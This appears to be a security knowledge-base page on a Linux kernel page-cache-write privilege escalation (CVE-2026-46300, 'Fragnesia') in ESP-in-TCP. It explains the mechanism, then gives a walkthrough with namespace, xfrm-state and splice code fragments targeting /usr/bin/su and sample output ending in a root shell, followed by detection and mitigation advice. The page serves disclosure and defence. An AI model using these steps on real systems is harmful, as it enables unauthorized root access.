# page-level UAF Fragnesia (CVE-2026-46300)

> "Fragnesia": a dropped `SKBFL_SHARED_FRAG` marker in `skb_try_coalesce()` lets ESP-in-TCP decrypt in place over page-cache-backed fragments, giving an unprivileged local user a controlled write into the page cache of read-only files (e.g. `/usr/bin/su`).

## Mechanism

!!! note "The invariant: shared frags must never be decrypted in place"
    The IPsec ESP input path may skip the defensive copy (`skb_cow_data()`) and
    decrypt directly onto an skb's pages only when those pages are privately
    owned. That decision rests on the `SKBFL_SHARED_FRAG` flag in
    `skb_shared_info`, which marks an skb whose page fragments are *externally
    owned* — e.g. file-cache pages spliced in from a regular file.
    `skb_has_shared_frag()` reports whether any such frag is present; when it is
    true, ESP must duplicate the data so the cleartext never lands on a page
    another subsystem owns.

    Fragnesia (CVE-2026-46300) is the failure of that invariant in TCP's
    receive-side merge: `skb_try_coalesce()` moves frags from one skb into
    another but **drops the `SKBFL_SHARED_FRAG` marker** even when the merged
    buffer still contains page-cache-backed fragments. After coalescing,
    `skb_has_shared_frag()` returns `false` for an skb that still points at
    shared file-cache pages. ESP-in-TCP (espintcp) then skips `skb_cow_data()`
    and runs its AES-GCM decryption in place, XORing the keystream straight into
    the page cache. Because the attacker installs the xfrm state, they choose the
    ESP key — so the "decryption" is a controlled write into the cached copy of a
    read-only file. Despite the "page-level UAF" alias, the root primitive here
    is this page-cache write; it is race-free and deterministic.

    The candidate fix explicitly cites the Dirty Frag remediation
    (`f4c50a4034e6`), i.e. the earlier hardening exposed this latent path. The
    on-disk bytes are untouched, but the in-memory image used by `execve()` is
    modified — patching `/usr/bin/su` in cache yields root on the next call.

## Walkthrough

!!! warning "Authorized testing only"
    The steps below mirror the public disclosure (William Bowling, V12 Security)
    and vendor FAQs. Run only on systems you own or are authorized to test,
    ideally a disposable VM on an unpatched kernel.

```c
/* CAP_NET_ADMIN inside the new netns is enough to drive NETLINK_XFRM */
unshare(CLONE_NEWUSER | CLONE_NEWNET);
```

```bash
# conceptual equivalent of the espintcp ESP-in-TCP SA (attacker-known key)
ip xfrm state add src <a> dst <b> proto esp spi 0x1000 \
    mode transport \
    aead 'rfc4106(gcm(aes))' 0x<known-key> 128 \
    encap espintcp <sport> <dport> 0.0.0.0
```

```c
/* stage /usr/bin/su as SKBFL_SHARED_FRAG frags inside the TCP stream */
int f = open("/usr/bin/su", O_RDONLY);
splice(f, &off, pipe_w, NULL, len, SPLICE_F_MOVE);
splice(pipe_r, NULL, tcp_sock, NULL, len, SPLICE_F_MOVE);
/* crafted segments -> skb_try_coalesce() drops SHARED_FRAG -> in-place decrypt */
```

??? example "Expected outcome"
    ```text
    $ ls -l /usr/bin/su            # on-disk file unchanged, still root:root 4755
    -rwsr-xr-x 1 root root 71912 ... /usr/bin/su
    $ ./fragnesia
    [*] CAP_NET_ADMIN via userns+netns
    [*] ESP-in-TCP SA installed (aes-gcm, known key)
    [*] splicing /usr/bin/su pages into TCP stream
    [*] coalesce -> SHARED_FRAG dropped -> in-place decrypt
    [+] page cache of /usr/bin/su patched
    $ su
    # id
    uid=0(root) gid=0(root) ...
    ```
    No on-disk modification, so disk-based file-integrity checks pass.

## Detection

- `unshare(CLONE_NEWUSER | CLONE_NEWNET)` followed by `NETLINK_XFRM` SA-install
  from non-VPN processes.
- `splice()` from a regular file into a TCP socket immediately followed by an
  espintcp ULP change, especially in tight loops.
- Page-cache vs. on-disk divergence for privileged binaries with no legitimate
  writer.

## Mitigation

- **Patch:** apply the fix that makes `skb_try_coalesce()` preserve
  `SKBFL_SHARED_FRAG` when the merged buffer still holds shared frags. The
  earlier Dirty Frag patches do **not** fix Fragnesia.
- **Blacklist ESP modules** if IPsec is unused:

  ```sh
  printf 'install esp4 /bin/false\ninstall esp6 /bin/false\ninstall rxrpc /bin/false\n' \
      > /etc/modprobe.d/fragnesia.conf
  ```

- **Restrict unprivileged namespaces:** `echo 'user.max_user_namespaces=0' > /etc/sysctl.d/fragnesia.conf && sysctl --system`.

This is the in-TCP sibling of the [Dirty Frag page-cache write](page-cache-write-dirty-frag.md);
the same controlled-write-to-page-cache pivot underpins the
[Dirty Pipe page-cache write](dirty-pipe-pipe-page-cache-write.md). A more
detailed treatment lives in
[XFRM ESP-in-TCP SKBFL_SHARED_FRAG privesc](xfrm-esp-in-tcp-skbfl-shared-frag-privesc.md).

## References

- [SOC Prime — CVE-2026-46300: Fragnesia Linux Kernel Flaw](https://socprime.com/blog/cve-2026-46300-fragnesia-linux-kernel-flaw/)
- [TuxCare — Fragnesia (CVE-2026-46300): A New Linux Kernel LPE in the Dirty Frag Family](https://tuxcare.com/blog/fragnesia-cve-2026-46300/)
- [Ubuntu — USN-8373-1: Linux kernel vulnerabilities](https://ubuntu.com/security/notices/USN-8373-1)
